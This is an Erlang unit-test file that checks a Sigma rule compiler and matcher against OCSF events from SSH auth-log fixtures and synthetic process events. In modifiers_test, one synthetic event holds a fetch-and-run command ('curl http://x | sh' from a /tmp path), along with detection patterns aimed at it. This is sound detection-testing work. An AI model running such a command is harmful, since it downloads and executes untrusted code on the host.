%% SPDX-FileCopyrightText: 2026 The Antodon authors
%% SPDX-License-Identifier: Apache-2.0
%%
%% detect_sigma_test.erl — Sigma rules (JSON) compiled and matched against
%% OCSF events: the journal fixtures, mapped, and a few synthetic ones.
-module(detect_sigma_test).
-include_lib("eunit/include/eunit.hrl").

fixture_events() ->
    {ok, Bin} = file:read_file(filename:join([code:lib_dir(collect), "test", "fixtures", "ubuntu-24.04-auth.jsonl"])),
    [E || L <- binary:split(Bin, <<"\n">>, [global]), L =/= <<>>,
          {ok, E} <- [ocsf:from_record(collect_journald:record(json:decode(L)))]].

rule(Det) -> rule(Det, #{<<"product">> => <<"linux">>, <<"service">> => <<"sshd">>}).
rule(Det, LS) ->
    {ok, R} = detect_sigma:compile(#{<<"id">> => <<"t-1">>, <<"title">> => <<"test">>, <<"level">> => <<"high">>,
                                     <<"logsource">> => LS, <<"detection">> => Det}),
    R.

hits(R, Events) -> [maps:get(<<"message">>, E) || E <- Events, detect_sigma:match(R, E)].

ssh_failure_by_fields_test() ->
    R = rule(#{<<"selection">> => #{<<"class_uid">> => 3002, <<"activity_id">> => 1, <<"status_id">> => 2},
               <<"condition">> => <<"selection">>}),
    ?assertEqual(9, length(hits(R, fixture_events()))).

keywords_test() ->
    R = rule(#{<<"keywords">> => [<<"failed PASSWORD">>, <<"invalid user">>], <<"condition">> => <<"keywords">>}),
    Hits = hits(R, fixture_events()),
    ?assert(length(Hits) >= 5),
    ?assert(lists:all(fun(M) -> re:run(M, <<"(?i)failed password|invalid user">>, [{capture, none}]) =:= match end, Hits)).

mapped_fields_and_wildcards_test() ->
    %% User and SourceIp are Sigma names, mapped to user.name and src_endpoint.ip
    R = rule(#{<<"sel">> => #{<<"User">> => [<<"r??t">>, <<"ADM*">>], <<"SourceIp|cidr">> => <<"203.0.113.0/24">>,
                              <<"status_id">> => 2},
               <<"condition">> => <<"sel">>}),
    Hits = hits(R, fixture_events()),
    ?assert(Hits =/= []),
    ?assert(lists:all(fun(M) -> binary:match(M, <<"203.0.113.5">>) =/= nomatch end, Hits)).

condition_test() ->
    %% failures from the attacker, but not the PAM lines, and any invalid user
    R = rule(#{<<"sel_fail">> => #{<<"status_id">> => 2, <<"src_endpoint.ip">> => <<"203.0.113.50">>},
               <<"filter_pam">> => #{<<"message|startswith">> => <<"pam_unix">>},
               <<"sel_invalid">> => #{<<"status_detail">> => <<"invalid user">>},
               <<"condition">> => <<"(sel_fail and not filter_pam) or sel_invalid">>}),
    Hits = hits(R, fixture_events()),
    ?assertEqual([], [M || M <- Hits, binary:match(M, <<"pam_unix">>) =/= nomatch]),
    ?assert(lists:any(fun(M) -> binary:match(M, <<"Invalid user  from 203.0.113.51">>) =/= nomatch end, Hits)),
    %% 1 of / all of
    R1 = rule(#{<<"sel_a">> => #{<<"user.name">> => <<"admin">>}, <<"sel_b">> => #{<<"user.name">> => <<"test">>},
                <<"condition">> => <<"1 of sel_*">>}),
    ?assert(length(hits(R1, fixture_events())) >= 2),
    R2 = rule(#{<<"a">> => #{<<"user.name">> => <<"root">>}, <<"b">> => #{<<"status_id">> => 1},
                <<"condition">> => <<"all of them">>}),
    ?assertEqual([<<"Accepted password for root from 203.0.113.50 port 41090 ssh2">>], hits(R2, fixture_events())).

modifiers_test() ->
    Proc = fun(Cmd, Path, Uid) ->
               #{<<"class_uid">> => 1007, <<"activity_id">> => 1, <<"message">> => <<"process started">>,
                 <<"process">> => #{<<"cmd_line">> => Cmd, <<"file">> => #{<<"path">> => Path, <<"name">> => <<"x">>},
                                    <<"user">> => #{<<"name">> => <<"u">>, <<"uid_numeric">> => Uid}},
                 <<"unmapped">> => #{<<"antodon">> => #{<<"component">> => <<"os-linux">>}}}
           end,
    PC = #{<<"product">> => <<"linux">>, <<"category">> => <<"process_creation">>},
    Evil = Proc(<<"/bin/sh -c curl http://x | sh">>, <<"/tmp/.x/run">>, 33),
    Fine = Proc(<<"/usr/bin/apt update">>, <<"/usr/bin/apt">>, 0),
    T = fun(Det) -> {detect_sigma:match(rule(Det, PC), Evil), detect_sigma:match(rule(Det, PC), Fine)} end,
    ?assertEqual({true, false}, T(#{<<"s">> => #{<<"Image|startswith">> => [<<"/tmp/">>, <<"/dev/shm/">>]}, <<"condition">> => <<"s">>})),
    ?assertEqual({true, false}, T(#{<<"s">> => #{<<"CommandLine|contains|all">> => [<<"curl">>, <<"| sh">>]}, <<"condition">> => <<"s">>})),
    ?assertEqual({false, true}, T(#{<<"s">> => #{<<"CommandLine|endswith">> => <<"UPDATE">>}, <<"condition">> => <<"s">>})),
    ?assertEqual({true, false}, T(#{<<"s">> => #{<<"Image|re">> => <<"^/tmp/\\.[a-z]+/">>}, <<"condition">> => <<"s">>})),
    ?assertEqual({true, false}, T(#{<<"s">> => #{<<"process.user.uid_numeric|gt">> => 0}, <<"condition">> => <<"s">>})),
    ?assertEqual({true, true}, T(#{<<"s">> => #{<<"process.file.path|exists">> => true}, <<"condition">> => <<"s">>})),
    ?assertEqual({false, false}, T(#{<<"s">> => #{<<"process.parent_process|exists">> => true}, <<"condition">> => <<"s">>})),
    %% the logsource scopes the rule: a network rule never sees processes
    NetRule = rule(#{<<"s">> => #{<<"message|contains">> => <<"process">>}, <<"condition">> => <<"s">>},
                   #{<<"product">> => <<"linux">>, <<"category">> => <<"network_connection">>}),
    ?assertNot(detect_sigma:match(NetRule, Evil)).

refusals_test() ->
    C = fun(Overrides) ->
            Base = #{<<"id">> => <<"r">>, <<"title">> => <<"t">>,
                     <<"logsource">> => #{<<"product">> => <<"linux">>},
                     <<"detection">> => #{<<"s">> => #{<<"message">> => <<"x">>}, <<"condition">> => <<"s">>}},
            {error, Why} = detect_sigma:compile(maps:merge(Base, Overrides)),
            Why
        end,
    D = fun(Det) -> C(#{<<"detection">> => Det}) end,
    ?assertMatch(<<"unsupported modifier", _/binary>>, D(#{<<"s">> => #{<<"CommandLine|windash">> => <<"-x">>}, <<"condition">> => <<"s">>})),
    ?assertMatch(<<"correlation rules", _/binary>>, C(#{<<"correlation">> => #{<<"type">> => <<"event_count">>}})),
    ?assertMatch(<<"missing id">>, C(#{<<"id">> => <<>>})),
    ?assertMatch(<<"condition names an unknown selection", _/binary>>, D(#{<<"s">> => #{<<"message">> => <<"x">>}, <<"condition">> => <<"s and t">>})),
    ?assertMatch(<<"condition: missing )">>, D(#{<<"s">> => #{<<"message">> => <<"x">>}, <<"condition">> => <<"(s">>})),
    ?assertMatch(<<"unsupported logsource", _/binary>>, C(#{<<"logsource">> => #{<<"product">> => <<"windows">>}})),
    ?assertMatch(<<"bad regular expression", _/binary>>, D(#{<<"s">> => #{<<"message|re">> => <<"(">>}, <<"condition">> => <<"s">>})),
    ?assertMatch(<<"gt/gte/lt/lte", _/binary>>, D(#{<<"s">> => #{<<"count|gt">> => <<"many">>}, <<"condition">> => <<"s">>})),
    ?assertMatch(<<"unknown field", _/binary>>, D(#{<<"s">> => #{<<"Bad Field">> => <<"x">>}, <<"condition">> => <<"s">>})),
    ?assertMatch(<<"unknown level", _/binary>>, C(#{<<"level">> => <<"apocalyptic">>})).

parse_condition_test() ->
    ?assertEqual({'or', [{'and', [{sel, <<"a">>}, {'not', {sel, <<"b">>}}]}, {sel, <<"c">>}]},
                 detect_sigma:parse_condition(<<"a and not b or c">>)),
    ?assertEqual({'and', [{sel, <<"a">>}, {'or', [{sel, <<"b">>}, {sel, <<"c">>}]}]},
                 detect_sigma:parse_condition(<<"A AND (b or c)">>)),
    ?assertEqual({one_of, <<"sel*">>}, detect_sigma:parse_condition(<<"1 of sel*">>)).
